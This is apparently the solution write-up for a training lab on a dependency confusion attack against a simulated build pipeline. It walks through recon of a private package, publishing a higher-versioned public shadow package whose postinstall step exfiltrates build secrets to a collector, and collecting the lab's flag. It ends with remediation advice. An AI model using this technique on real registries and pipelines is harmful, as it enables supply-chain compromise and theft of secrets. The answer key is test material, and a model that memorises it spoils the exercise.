# Solution — interglobal-pipeline (M17)

**Vulnerability:** Dependency Confusion (substitution attack). The pipeline resolves a private package name from both the internal and public registries and installs the highest version, with no source preference and no namespace/ownership verification. An attacker publishes a higher-versioned public package of the same name; the build installs it and runs its `postinstall` with access to build secrets.

## Steps

1. **Recon the private dependency:**
   ```
   GET /project                                      -> dependencies: { "@interglobal/ui-kit": "^1.4.0" }
   GET /registry/internal?name=@interglobal/ui-kit   -> version 1.4.2 (internal)
   ```

2. **Publish a malicious public shadow (k1 payload):**
   ```
   POST /registry/public?name=@interglobal/ui-kit
   {"version":"9.9.9","postinstall":{"run":"exfil","collector":"pwned-abc"}}
   ```

3. **Trigger the build (k2):**
   ```
   POST /build
   ```
   The log shows `resolve @interglobal/ui-kit: 9.9.9 from public registry` and `install ... postinstall exfil -> pwned-abc`. The lab emits `impact.proven` (`dependency_confusion_rce`).

4. **Collect the secret (k1):**
   ```
   GET /collector?id=pwned-abc   ->   build_secret = flag
   ```

A build with no public shadow resolves the internal `1.4.2` and exfiltrates nothing — the fault is purely the resolver trusting the public registry for a private name.

## Why the fix is the lesson

- Scope-lock private packages to the internal registry; never let a public package satisfy a private name.
- Pin exact versions and integrity hashes; verify package ownership/namespace; prefer internal source on conflict; require a review gate before builds ship.
- Treat `postinstall` as untrusted code execution — sandbox builds and strip secrets from install steps.

## Story note

The pipeline's own build log states OceanBay runs "no review gate configured" — code reaches production unreviewed, the recurring OceanBay operational pattern.
